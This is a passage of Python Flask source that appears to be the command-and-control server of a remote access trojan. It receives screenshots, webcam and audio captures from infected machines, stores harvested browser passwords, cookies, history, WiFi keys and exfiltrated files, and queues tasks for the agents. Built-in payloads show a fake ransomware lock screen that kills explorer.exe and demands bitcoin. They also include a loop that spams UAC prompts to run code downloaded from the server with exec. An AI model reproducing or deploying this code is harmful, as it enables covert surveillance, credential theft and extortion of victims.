                                  datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z') ))
                    except Exception as e:
                        app.logger.error(f"Error storing wifi: {str(e)}")
                        continue

            if 'screenshot' in data:
                try:
                    if isinstance(data['screenshot'], str):
                        image_data = base64.b64decode(data['screenshot'])
                    else:
                        image_data = data['screenshot']
                    
                    if len(image_data) > 10 * 1024 * 1024:
                        raise ValueError("Screenshot too large")
                    
                    c.execute('''INSERT INTO screenshots 
                                VALUES (?, ?, ?, ?)''',
                             (None, data['agent_id'],
                              image_data,
                              datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z') ))
                    
                    # Get the inserted screenshot ID
                    screenshot_id = c.lastrowid
                except Exception as e:
                    app.logger.error(f"Error storing screenshot: {str(e)}")
                
                # Emit new_screenshot event after successful insert
                try:
                    socketio.emit('new_screenshot', {
                        'agent_id': data['agent_id'],
                        'screenshot_id': screenshot_id,
                        'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')
                    })
                except Exception as e:
                    app.logger.error(f"Error emitting new_screenshot event: {str(e)}")

            # Handle automatic webcam captures during checkin
            if 'webcam' in data:
                try:
                    if isinstance(data['webcam'], str):
                        image_data = base64.b64decode(data['webcam'])
                    else:
                        image_data = data['webcam']

                    if len(image_data) > 10 * 1024 * 1024:
                        raise ValueError("Webcam image too large")

                    c.execute('''INSERT INTO webcam_captures
                                VALUES (?, ?, ?, ?)''',
                             (None, data['agent_id'],
                              image_data,
                              datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z') ))

                    # Get the inserted webcam capture ID
                    capture_id = c.lastrowid
                except Exception as e:
                    app.logger.error(f"Error storing webcam: {str(e)}")

                # Emit new_webcam event after successful insert
                try:
                    socketio.emit('new_webcam', {
                        'agent_id': data['agent_id'],
                        'capture_id': capture_id,
                        'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')
                    })
                except Exception as e:
                    app.logger.error(f"Error emitting new_webcam event: {str(e)}")

            c.execute('''SELECT id, task_type, task_data FROM tasks
                         WHERE agent_id=? AND status='pending'
                         ORDER BY created_at LIMIT 1''',
                     (data['agent_id'],))
            task = c.fetchone()

            if task:
                c.execute("UPDATE tasks SET status='executing' WHERE id=?", (task[0],))
                
                # Notify clients that task is now executing
                socketio.emit('task_executing', {
                    'task_id': task[0],
                    'agent_id': data['agent_id']
                })

                response = {
                    'task_id': task[0],
                    'type': task[1],
                    'data': json.loads(task[2])
                }
            else:
                response = {'type': 'noop'}

            conn.commit()
            conn.close()

            encrypted_response = SecureComms.encrypt(response)
            return Response(encrypted_response,
                          mimetype='application/octet-stream')

        except Exception as e:
            app.logger.error(f"Checkin error: {str(e)}")
            if conn:
                conn.rollback()
                conn.close()
            return Response(SecureComms.encrypt({'type': 'noop'}),
                          mimetype='application/octet-stream')

    @app.route('/api/screenshots/<int:screenshot_id>', methods=['DELETE'])
    @login_required
    def delete_screenshot(screenshot_id):
        conn = None
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            
            c.execute("SELECT id, agent_id FROM screenshots WHERE id = ?", (screenshot_id,))
            screenshot = c.fetchone()
            
            if not screenshot:
                return jsonify({"status": "error", "message": "Screenshot not found"}), 404
                
            c.execute("DELETE FROM screenshots WHERE id = ?", (screenshot_id,))
            
            conn.commit()
            
            socketio.emit('screenshot_deleted', {
                'screenshot_id': screenshot_id,
                'agent_id': screenshot[1]
            })
            
            return jsonify({"status": "success"}), 200
            
        except Exception as e:
            app.logger.error(f"Error deleting screenshot: {str(e)}")
            if conn:
                conn.rollback()
            return jsonify({"status": "error", "message": str(e)}), 500
        finally:
            if conn:
                conn.close()

    # Webcam capture endpoints
    @app.route('/api/webcam_captures/<int:capture_id>')
    @login_required
    def get_webcam_capture_api(capture_id):
        conn = sqlite3.connect(CONFIG.database)
        c = conn.cursor()
        c.execute("SELECT image FROM webcam_captures WHERE id=?", (capture_id,))
        result = c.fetchone()
        conn.close()

        if not result or not result[0]:
            return jsonify({"status": "error", "message": "Webcam capture not found"}), 404

        return send_file(
            io.BytesIO(result[0]),
            mimetype='image/jpeg',
            download_name=f"webcam_{capture_id}.jpg"
        )

    @app.route('/api/webcam_captures', methods=['GET'])
    @login_required
    def get_webcam_captures():
        try:
            agent_id = request.args.get('agent_id')
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()

            if agent_id:
                c.execute('''SELECT wc.id, wc.timestamp, a.hostname, a.id as agent_id
                             FROM webcam_captures wc LEFT JOIN agents a ON wc.agent_id = a.id
                             WHERE wc.agent_id=? ORDER BY wc.timestamp DESC LIMIT 50''', (agent_id,))
            else:
                c.execute('''SELECT wc.id, wc.timestamp, a.hostname, a.id as agent_id
                             FROM webcam_captures wc LEFT JOIN agents a ON wc.agent_id = a.id
                             ORDER BY wc.timestamp DESC LIMIT 50''')

            captures = [dict(zip(['id', 'timestamp', 'hostname', 'agent_id'], row))
                       for row in c.fetchall()]

            conn.close()
            return jsonify({'status': 'success', 'captures': captures})
        except Exception as e:
            app.logger.error(f"Error fetching webcam captures: {str(e)}")
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/webcam_captures/<int:capture_id>', methods=['DELETE'])
    @login_required
    def delete_webcam_capture(capture_id):
        conn = None
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()

            c.execute("SELECT id, agent_id FROM webcam_captures WHERE id = ?", (capture_id,))
            capture = c.fetchone()

            if not capture:
                return jsonify({"status": "error", "message": "Webcam capture not found"}), 404

            c.execute("DELETE FROM webcam_captures WHERE id = ?", (capture_id,))

            conn.commit()

            socketio.emit('webcam_capture_deleted', {
                'capture_id': capture_id,
                'agent_id': capture[1]
            })

            return jsonify({"status": "success"}), 200

        except Exception as e:
            app.logger.error(f"Error deleting webcam capture: {str(e)}")
            if conn:
                conn.rollback()
            return jsonify({"status": "error", "message": str(e)}), 500
        finally:
            if conn:
                conn.close()

    @app.route('/api/audio_captures/<int:capture_id>', methods=['DELETE'])
    @login_required
    def delete_audio_capture(capture_id):
        conn = None
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            c.execute("DELETE FROM audio_captures WHERE id = ?", (capture_id,))
            conn.commit()
            return jsonify({"status": "success"}), 200
        except Exception as e:
            app.logger.error(f"Error deleting audio capture: {str(e)}")
            if conn:
                conn.rollback()
            return jsonify({"status": "error", "message": str(e)}), 500
        finally:
            if conn:
                conn.close()

    @app.route('/api/agents/<string:agent_id>', methods=['DELETE'])
    @login_required
    def delete_agent(agent_id):
        conn = None
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            
            # First check if agent exists
            c.execute("SELECT id FROM agents WHERE id=?", (agent_id,))
            if not c.fetchone():
                return jsonify({"status": "error", "message": "Agent not found"}), 404
                
            # Delete related data first to maintain referential integrity
            c.execute("DELETE FROM tasks WHERE agent_id=?", (agent_id,))
            c.execute("DELETE FROM screenshots WHERE agent_id=?", (agent_id,))
            c.execute("DELETE FROM credentials WHERE agent_id=?", (agent_id,))
            c.execute("DELETE FROM stolen_data WHERE agent_id=?", (agent_id,))
            c.execute("DELETE FROM browser_history WHERE agent_id=?", (agent_id,))
            
            # Now delete the agent
            c.execute("DELETE FROM agents WHERE id=?", (agent_id,))
            
            conn.commit()
            
            # Notify clients via websocket
            socketio.emit('agent_deleted', {
                'agent_id': agent_id,
                'message': f'Agent {agent_id} was deleted'
            })
            
            return jsonify({
                "status": "success",
                "message": f"Agent {agent_id} and all related data deleted"
            })
            
        except Exception as e:
            app.logger.error(f"Error deleting agent {agent_id}: {str(e)}")
            if conn:
                conn.rollback()
            return jsonify({
                "status": "error",
                "message": str(e)
            }), 500
        finally:
            if conn:
                conn.close()



    @app.route('/api/task', methods=['POST'])
    @login_required
    def create_task():
        try:
            if request.content_type != 'application/json':
                return jsonify({
                    "status": "error", 
                    "message": "Content-Type must be application/json"
                }), 415

            data = request.get_json()
            if not data:
                return jsonify({
                    "status": "error", 
                    "message": "No JSON data provided"
                }), 400
            
            required_fields = ['agent_id', 'task_type']
            if not all(field in data for field in required_fields):
                return jsonify({
                    "status": "error", 
                    "message": f"Missing required fields: {required_fields}"
                }), 400
            
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            
            task_data = data.get('task_data', {})
            task_type = data['task_type']

            # Intercept #captureaudio command
            if task_type == 'shell' and task_data.get('cmd', '').strip().startswith('#captureaudio'):
                parts = task_data.get('cmd', '').strip().split()
                seconds = 15
                if len(parts) > 1:
                    try:
                        seconds = int(parts[1])
                    except ValueError:
                        pass
                task_type = 'audio_capture'
                task_data = {'seconds': seconds}

            # Intercept #fakeransom command
            if task_type == 'shell' and task_data.get('cmd', '').strip() == '#fakeransom':
                task_type = 'execute_python'
                ransom_html = """
<!DOCTYPE html>
<html lang="en" class="notranslate" translate="no">
<head>
    <meta name="google" content="notranslate" />
    <title>FINAL WARNING</title>
    <style>
        body { background-color: #000; color: #ff0000; font-family: 'Courier New', Courier, monospace; margin: 0; padding: 0; overflow: hidden; display: flex; justify-content: center; align-items: center; height: 100vh; }
        .container { text-align: center; border: 5px solid #ff0000; padding: 50px; max-width: 80%; background: rgba(20, 0, 0, 0.9); box-shadow: 0 0 50px #ff0000; }
        h1 { font-size: 4em; margin: 0; animation: blink 1s infinite; }
        @keyframes blink { 0% { opacity: 1; } 50% { opacity: 0; } 100% { opacity: 1; } }
        .message { font-size: 1.5em; margin: 20px 0; }
        .timer { font-size: 3em; font-weight: bold; color: #fff; margin: 30px 0; }
        .id { color: #888; font-size: 0.9em; margin-top: 40px; }
        .footer { margin-top: 50px; color: #ff0000; font-weight: bold; }
    </style>
</head>
<body>
    <div class="container">
        <h1>ALL YOUR FILES ARE ENCRYPTED</h1>
        <div class="message">
            Your system has been infected with GLYCON-X Ransomware.<br>
            All documents, photos, databases and other important files have been encrypted using AES-256.<br>
            Any attempt to restore files manually will result in permanent data loss.
        </div>
        <div class="message">TIME REMAINING UNTIL PRIVATE KEY DELETION:</div>
        <div class="timer" id="timer">72:00:00</div>
        <div class="message">PAY 0.5 BTC TO: 1GlyconXvP7V1vE9vM5Z3xP3zT8vN5q4r</div>
        <div class="footer">DO NOT SHUT DOWN OR RESTART YOUR COMPUTER</div>
        <div class="id" id="sysid">SYSTEM ID: </div>
    </div>
    <script>
        function updateTimer() {
            let h = 71, m = 59, s = 59;
            setInterval(() => {
                s--;
                if (s < 0) { s = 59; m--; }
                if (m < 0) { m = 59; h--; }
                document.getElementById('timer').innerText = 
                    (h < 10 ? '0'+h : h) + ":" + (m < 10 ? '0'+m : m) + ":" + (s < 10 ? '0'+s : s);
            }, 1000);
        }
        document.getElementById('sysid').innerText += Math.random().toString(36).substr(2, 9).toUpperCase();
        updateTimer();
    </script>
</body>
</html>
"""
                python_payload = f"""
import os
import tempfile
import base64
import subprocess
import winreg

def get_browser_path():
    paths = [
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\msedge.exe"),
        (winreg.HKEY_CURRENT_USER, r"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\msedge.exe"),
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\chrome.exe"),
        (winreg.HKEY_CURRENT_USER, r"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\chrome.exe")
    ]
    for root, key_path in paths:
        try:
            with winreg.OpenKey(root, key_path) as key:
                return winreg.QueryValue(key, None)
        except:
            continue
    
    common = [
        r"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
        r"C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe",
        r"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
        r"C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe"
    ]
    for p in common:
        if os.path.exists(p): return p
    return "msedge.exe"

html_content = {repr(ransom_html)}
temp_dir = tempfile.gettempdir()
html_path = os.path.join(temp_dir, "gl_ransom.html")

with open(html_path, "w", encoding="utf-8") as f:
    f.write(html_content)

# Kill explorer to prevent user from escaping easily
subprocess.run(["taskkill", "/F", "/IM", "explorer.exe"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

browser_path = get_browser_path()
is_chrome = "chrome.exe" in browser_path.lower()

cmd = [browser_path, "--kiosk", f"file:///{{html_path}}", "--no-first-run", "--no-default-browser-check"]
if not is_chrome:
    cmd.append("--edge-kiosk-type=fullscreen")

subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
result = f"Ransomware screen deployed successfully using {{browser_path}}"
"""
                task_data = {'code': python_payload}

            # Intercept #clearransom command
            elif task_type == 'shell' and task_data.get('cmd', '').strip() == '#clearransom':
                task_type = 'execute_python'
                python_payload = """
import os
import subprocess
import tempfile

# Kill Edge browser
subprocess.run(["taskkill", "/F", "/IM", "msedge.exe"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
subprocess.run(["taskkill", "/F", "/IM", "chrome.exe"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

# Restart Explorer
subprocess.Popen(["explorer.exe"], start_new_session=True)

# Clean up temporary file
temp_dir = tempfile.gettempdir()
html_path = os.path.join(temp_dir, "gl_ransom.html")
if os.path.exists(html_path):
    try:
        os.remove(html_path)
    except:
        pass

result = "Ransomware screen cleared and Explorer restarted"
"""
                task_data = {'code': python_payload}
            # Intercept #uacloop command
            elif task_type == 'shell' and task_data.get('cmd', '').strip() == '#uacloop':
                c.execute("SELECT server_url FROM agent_configurations ORDER BY timestamp DESC LIMIT 1")
                row = c.fetchone()
                server_url = row[0].rstrip('/') if row else request.url_root.rstrip('/')
                task_type = 'execute_python'
                python_payload = f"""
import os, sys, ctypes, threading, time
def uac_loop():
    server_url = {repr(server_url)}
    agent_cmd = f"import urllib3;urllib3.disable_warnings();import requests;exec(requests.get('{server_url}/a/d',verify=False).text)"
    pyw = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
    if not os.path.exists(pyw): pyw = sys.executable
    params = f'/c ""{{pyw}}" -c "{{agent_cmd}}""'
    while True:
        ret = ctypes.windll.shell32.ShellExecuteW(None, "runas", "cmd.exe", params, None, 0)
        if int(ret) > 32: break
        elif int(ret) == 5: time.sleep(0.5); continue
        else: break
threading.Thread(target=uac_loop, daemon=True).start()
result = "UAC loop started"
"""
                task_data = {'code': python_payload.strip()}

            if task_type == 'execute_python':
                task_data = prepare_execute_python_task_data(task_data, request.url_root.rstrip('/'))

            c.execute("INSERT INTO tasks VALUES (?, ?, ?, ?, ?, ?, ?)",
                    (None, 
                    data['agent_id'], 
                    task_type, 
                    json.dumps(task_data),
                    'pending', 
                    datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z') , 
                    None))
            
            conn.commit()
            task_id = c.lastrowid
            
            if data['task_type'] == 'websocket':
                ws_connected = 1 if data.get('action') == 'start' else 0
                c.execute("UPDATE agents SET ws_connected=? WHERE id=?",
                        (ws_connected, data['agent_id']))
                conn.commit()
            elif data['task_type'] == 'remote_desktop':
                rd_connected = 1 if data.get('action') == 'start' else 0
                c.execute("UPDATE agents SET rd_connected=? WHERE id=?",
                        (rd_connected, data['agent_id']))
                conn.commit()
            
            conn.close()
            
            socketio.emit('new_task', {
                'task_id': task_id,
                'agent_id': data['agent_id'],
                'task_type': data['task_type']
            })
            
            # Notify terminal about task creation
            socketio.emit('terminal_output', {
                'agent_id': data['agent_id'],
                'output': f'[*] Task created: {data["task_type"]} (ID: {task_id})',
                'task_type': data['task_type'],
                'task_id': task_id
            }, room=f"terminal_{data['agent_id']}", namespace='/terminal')
            
            return jsonify({
                "status": "success", 
                "task_id": task_id
            })

        except Exception as e:
            app.logger.error(f"Error creating task: {str(e)}")
            return jsonify({
                "status": "error", 
                "message": str(e)
            }), 500


    @app.route('/api/task_result', methods=['POST'])
    def task_result():
        conn = None
        try:
            # Decrypt and validate incoming data
            if not request.data:
                return jsonify({'status': 'error', 'message': 'No data provided'}), 400
                
            data = SecureComms.decrypt(request.data)
            if not data or 'task_id' not in data or 'agent_id' not in data:
                return jsonify({'status': 'error', 'message': 'Invalid task result format'}), 400
                
            app.logger.info(f"Processing task result for task ID: {data['task_id']} (Type: {data.get('task_type')})")
            
            # Debug: Log the result keys
            if data.get('result'):
                app.logger.info(f"Result keys: {list(data['result'].keys())}")

            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            
            # Update task status
            c.execute('''UPDATE tasks SET status='completed', completed_at=?
                        WHERE id=?''', 
                    (datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z') , data['task_id']))
            
            # Universal terminal output for all task completions
            result_data = data.get('result', {})
            term_msg = {
                'agent_id': data['agent_id'],
                'task_id': data['task_id'],
                'task_type': data['task_type'],
                'current_dir': result_data.get('current_dir', '') if isinstance(result_data, dict) else ''
            }

            if data['task_type'] in ['terminal', 'shell', 'execute_python']:
                if isinstance(result_data, dict):
                    term_msg['command'] = result_data.get('command', '')
                    term_msg['output'] = result_data.get('output', result_data.get('message', ''))
                    term_msg['error'] = result_data.get('error', '')
                else:
                    term_msg['output'] = str(result_data)
            else:
                s_status = 'completed'
                s_msg = f"Task {data['task_type']} finished"
                if isinstance(result_data, dict):
                    s_status = result_data.get('status', 'completed')
                    s_msg = result_data.get('message', f"Task {data['task_type']} finished")
                term_msg['output'] = f"[+] {data['task_type'].upper()} task completed: {s_msg} ({s_status})"

            # Persist execution output for all tasks (except background shellcode which posts via /api/shellcode_output)
            # so any completed task can be inspected in Task Details
            if data['task_type'] != 'shellcode':
                try:
                    c.execute('''
                        CREATE TABLE IF NOT EXISTS shellcode_outputs (
                            id INTEGER PRIMARY KEY AUTOINCREMENT,
                            agent_id TEXT NOT NULL,
                            status TEXT NOT NULL,
                            message TEXT,
                            output TEXT,
                            timestamp TEXT NOT NULL,
                            task_id INTEGER
                        )
                    ''')
                    try:
                        c.execute("ALTER TABLE shellcode_outputs ADD COLUMN task_id INTEGER")
                    except sqlite3.OperationalError:
                        pass

                    out_status = result_data.get('status', 'completed') if isinstance(result_data, dict) else 'completed'
                    out_message = result_data.get('message', f"{data['task_type']} completed") if isinstance(result_data, dict) else f"{data['task_type']} completed"
                    out_text = ''
                    if data['task_type'] in ['terminal', 'shell', 'execute_python']:
                        out_text = term_msg.get('output', '') or ''
                        err_text = term_msg.get('error', '') or ''
                        if err_text and err_text not in out_text:
                            out_text = f"{out_text}\n{err_text}".strip() if out_text else err_text
                    elif isinstance(result_data, dict):
                        # Summarize non-binary result fields for inspection
                        summary_fields = {}
                        for k, v in result_data.items():
                            if k in ('screenshot', 'webcam', 'audio', 'data', 'zip_content'):
                                summary_fields[k] = f"<{len(str(v))} bytes base64>"
                            elif k in ('credentials', 'history', 'wifi', 'results') and isinstance(v, list):
                                summary_fields[k] = f"<{len(v)} items captured>"
                            else:
                                summary_fields[k] = v
                        if summary_fields.get('output'):
                            out_text = str(summary_fields['output'])
                        elif summary_fields.get('error'):
                            out_text = f"Error: {summary_fields['error']}"
                        elif len(summary_fields) > 0:
                            out_text = json.dumps(summary_fields, indent=2)
                    elif result_data:
                        out_text = str(result_data)

                    ts_now = datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')

                    c.execute(
                        '''INSERT INTO shellcode_outputs (agent_id, task_id, status, message, output, timestamp)
                           VALUES (?, ?, ?, ?, ?, ?)''',
                        (data['agent_id'], data['task_id'], out_status, out_message, out_text, ts_now)
                    )
                    socketio.emit('shellcode_output', {
                        'agent_id': data['agent_id'],
                        'task_id': data['task_id'],
                        'status': out_status,
                        'message': out_message,
                        'output': out_text,
                        'timestamp': ts_now
                    })
                except Exception as out_err:
                    app.logger.error(f"Error storing {data['task_type']} output: {out_err}")

            socketio.emit('terminal_output', term_msg, room=f"terminal_{data['agent_id']}", namespace='/terminal')

            # Handle different task types
            if data['task_type'] == 'steal_cookies' and data.get('result') and data['result'].get('results'):
                app.logger.info(f"Processing cookie data from {len(data['result']['results'])} browsers")
                
                for result in data['result']['results']:
                    try:
                        # Validate required fields
                        if 'browser' not in result:
                            app.logger.error("Missing browser field in cookie result")
                            continue
                            
                        if 'zip_content' not in result:
                            app.logger.error(f"Missing zip_content in {result['browser']} cookie result")
                            continue
                            
                        # Decode and validate cookie data
                        try:
                            cookie_data = base64.b64decode(result['zip_content'])
                            if not cookie_data:
                                app.logger.error(f"Empty cookie data for {result['browser']}")
                                continue
                                
                            # Verify the data is valid JSON
                            try:
                                json.loads(cookie_data.decode('utf-8'))
                            except ValueError:
                                app.logger.error(f"Invalid JSON in {result['browser']} cookie data")
                                continue
                                
                        except Exception as e:
                            app.logger.error(f"Failed to decode {result['browser']} cookie data: {str(e)}")
                            continue
                        
                        # Store in database
                        c.execute('''INSERT INTO stolen_data 
                                    (agent_id, browser, data_type, content, system_info, timestamp)
                                    VALUES (?, ?, ?, ?, ?, ?)''',
                                (data['agent_id'],
                                result['browser'],
                                'cookies',
                                sqlite3.Binary(cookie_data),
                                json.dumps(result.get('system_info', {})),
                                datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z') ))
                        
                        app.logger.info(f"Successfully stored {result['browser']} cookies")
                        
                    except Exception as e:
                        app.logger.error(f"Failed to process {result.get('browser', 'unknown')} cookies: {str(e)}")
                        continue
            
            # Handle websocket status updates
            if data['task_type'] == 'websocket' and data.get('result'):
                result = data['result']
                ws_connected = 1 if (result.get('status') == 'success' and
                                'connected' in (result.get('message') or '').lower()) else 0
                c.execute('''UPDATE agents SET ws_connected=? WHERE id=?''',
                        (ws_connected, data['agent_id']))

                socketio.emit('ws_status', {
                    'agent_id': data['agent_id'],
                    'action': result.get('action', ''),
                    'status': 'success' if ws_connected else 'error',
                    'message': result.get('message', '')
                }, room=f"terminal_{data['agent_id']}", namespace='/terminal')

            # Handle remote desktop status updates
            if data['task_type'] == 'remote_desktop' and data.get('result'):
                result = data['result']
                rd_connected = 1 if (result.get('status') == 'success' and
                                'connected' in (result.get('message') or '').lower()) else 0
                c.execute('''UPDATE agents SET rd_connected=? WHERE id=?''',
                        (rd_connected, data['agent_id']))

                socketio.emit('rd_status', {
                    'agent_id': data['agent_id'],
                    'action': result.get('action', ''),
                    'status': 'success' if rd_connected else 'error',
                    'message': result.get('message', '')
                }, room=f"remote_desktop_{data['agent_id']}", namespace='/remote_desktop')
            
            # Handle file uploads (exfiltration)
            if data['task_type'] == 'upload' and data.get('result'):
                result = data['result']
                if result.get('data'):
                    try:
                        file_content = base64.b64decode(result['data'])
                        filename = result.get('filename', 'uploaded_file')
                        
                        c.execute('''INSERT INTO stolen_data 
                                    (agent_id, browser, data_type, content, system_info, timestamp)
                                    VALUES (?, ?, ?, ?, ?, ?)''',
                                (data['agent_id'],
                                filename, # Store filename in browser column
                                'file',   # data_type
                                sqlite3.Binary(file_content),
                                json.dumps({'size': result.get('size', 0)}),
                                datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z') ))
                        
                        app.logger.info(f"File {filename} exfiltrated from agent {data['agent_id']}")
                    except Exception as e:
                        app.logger.error(f"Error storing exfiltrated file: {str(e)}")

            # Handle terminal output
            if data['task_type'] == 'terminal' and data.get('result') and data['result'].get('terminal', False):
                result = data['result']
                socketio.emit('terminal_output', {
                    'agent_id': data['agent_id'],
                    'command': result.get('command', ''),
                    'output': result.get('output', ''),
                    'error': result.get('error', ''),
                    'current_dir': result.get('current_dir', ''),
                    'task_id': data['task_id']
                }, room=f"terminal_{data['agent_id']}", namespace='/terminal')

            # Handle screenshots
            if data['task_type'] == 'screenshot' and data.get('result') and 'screenshot' in data['result']:
                try:
                    image_data = base64.b64decode(data['result']['screenshot'])
                    c.execute('''INSERT INTO screenshots
                                VALUES (?, ?, ?, ?)''',
                            (None, data['agent_id'],
                            image_data,
                            datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')))
                    screenshot_id = c.lastrowid
                    
                    # Emit new_screenshot event
                    socketio.emit('new_screenshot', {
                        'agent_id': data['agent_id'],
                        'screenshot_id': screenshot_id,
                        'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')
                    })
                except Exception as e:
                    app.logger.error(f"Error storing screenshot: {str(e)}")

            # Handle webcam images
            if data['task_type'] == 'webcam' and data.get('result') and 'webcam' in data['result']:
                try:
                    image_data = base64.b64decode(data['result']['webcam'])
                    c.execute('''INSERT INTO webcam_captures
                                VALUES (?, ?, ?, ?)''',
                            (None, data['agent_id'],
                            image_data,
                            datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')))
                    capture_id = c.lastrowid
                    
                    # Emit new_webcam event
                    socketio.emit('new_webcam', {
                        'agent_id': data['agent_id'],
                        'capture_id': capture_id,
                        'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')
                    })
                except Exception as e:
                    app.logger.error(f"Error storing webcam image: {str(e)}")

            # Handle audio captures
            if data['task_type'] == 'audio_capture' and data.get('result') and 'audio' in data['result']:
                try:
                    audio_data = base64.b64decode(data['result']['audio'])
                    c.execute('''INSERT INTO audio_captures (agent_id, audio, timestamp)
                                VALUES (?, ?, ?)''',
                            (data['agent_id'],
                            audio_data,
                            datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')))
                    capture_id = c.lastrowid
                    
                    # Emit new_audio event
                    socketio.emit('new_audio', {
                        'agent_id': data['agent_id'],
                        'capture_id': capture_id,
                        'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')
                    })
                except Exception as e:
                    app.logger.error(f"Error storing audio capture: {str(e)}")

            # Handle credential harvesting
            if data['task_type'] == 'harvest_creds' and data.get('result') and data['result'].get('credentials'):
                app.logger.info(f"Processing credential harvesting results for agent {data['agent_id']}")
                result = data['result']
                # Store browser credentials
                if 'credentials' in result:
                    app.logger.info(f"Storing {len(result['credentials'])} credentials")
                    for cred in result['credentials']:
                        try:
                            # Check if this credential already exists
                            c.execute('''SELECT id FROM credentials
                                        WHERE agent_id=? AND browser=? AND url=? AND username=? AND password=?''',
                                     (data['agent_id'], cred.get('browser', 'unknown'),
                                      cred.get('url', ''), cred.get('username', ''),
                                      cred.get('password', '')))
                            existing = c.fetchone()

                            if existing:
                                app.logger.info(f"Credential already exists, skipping: {cred.get('browser')} - {cred.get('url')}")
                                continue

                            c.execute('''INSERT INTO credentials
                                        VALUES (?, ?, ?, ?, ?, ?, ?)''',
                                     (None, data['agent_id'], cred.get('browser', 'unknown'),
                                      cred.get('url', ''), cred.get('username', ''),
                                      cred.get('password', ''), datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')))
                            conn.commit()
                            app.logger.info(f"Stored credential: {cred.get('browser')} - {cred.get('url')}")
                        except Exception as e:
                            app.logger.error(f"Error storing browser credential: {str(e)}")

                # Store browser history
                if 'history' in result:
                    app.logger.info(f"Storing {len(result['history'])} history entries")
                    for hist in result['history']:
                        try:
                            # Check if this history entry already exists
                            c.execute('''SELECT id FROM browser_history
                                        WHERE agent_id=? AND browser=? AND profile=? AND url=? AND title=?''',
                                     (data['agent_id'], hist.get('browser', 'unknown'),
                                      hist.get('profile', ''), hist.get('url', ''),
                                      hist.get('title', '')))
                            existing = c.fetchone()

                            if existing:
                                app.logger.info(f"History entry already exists, skipping: {hist.get('browser')} - {hist.get('url')}")
                                continue

                            c.execute('''INSERT INTO browser_history
                                        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)''',
                                     (None, data['agent_id'], hist.get('browser', 'unknown'),
                                      hist.get('profile', ''), hist.get('url', ''),
                                      hist.get('title', ''), hist.get('visit_count', 0),
                                      hist.get('last_visit_time', 0), datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')))
                            conn.commit()
                            app.logger.info(f"Stored history: {hist.get('browser')} - {hist.get('url')}")
                        except Exception as e:
                            app.logger.error(f"Error storing browser history: {str(e)}")

                # Store WiFi passwords (if any new ones)
                if 'wifi' in result:
                    app.logger.info(f"Storing {len(result['wifi'])} WiFi passwords")
                    for wifi in result['wifi']:
                        try:
                            # Check if this WiFi credential already exists
                            c.execute('''SELECT id FROM credentials
                                        WHERE agent_id=? AND browser='wifi' AND username=? AND password=?''',
                                     (data['agent_id'], wifi.get('ssid', ''),
                                      wifi.get('password', '')))
                            existing = c.fetchone()

                            if existing:
                                app.logger.info(f"WiFi credential already exists, skipping: {wifi.get('ssid')}")
                                continue

                            c.execute('''INSERT INTO credentials
                                        VALUES (?, ?, ?, ?, ?, ?, ?)''',
                                     (None, data['agent_id'], 'wifi', '', wifi.get('ssid', ''),
                                      wifi.get('password', ''), datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')))
                            conn.commit()
                            app.logger.info(f"Stored WiFi: {wifi.get('ssid')}")
                        except Exception as e:
                            app.logger.error(f"Error storing WiFi password: {str(e)}")
            
            conn.commit()
            
            # Notify clients of task completion
            socketio.emit('task_complete', {
                'task_id': data['task_id'],
                'agent_id': data['agent_id'],
                'task_type': data['task_type']
            })
            
            return jsonify({'status': 'success'})
            
        except Exception as e:
            app.logger.error(f"Task result processing error: {str(e)}")
            if conn:
                try:
                    conn.rollback()
                except:
                    pass
            return jsonify({'status': 'error', 'message': str(e)}), 500
        finally:
            if conn:
                conn.close()

    @app.route('/api/download_stolen_data/<int:data_id>')
    @login_required
    def download_stolen_data(data_id):
        conn = sqlite3.connect(CONFIG.database)
        c = conn.cursor()
        
        c.execute("SELECT browser, content, data_type FROM stolen_data WHERE id=?", (data_id,))
        data = c.fetchone()
        conn.close()
        
        if not data:
            return jsonify({"status": "error", "message": "Data not found"}), 404
        
        filename_val, content, data_type = data
        
        if data_type == 'file':
            mimetype = 'application/octet-stream'
            download_name = filename_val
        else:
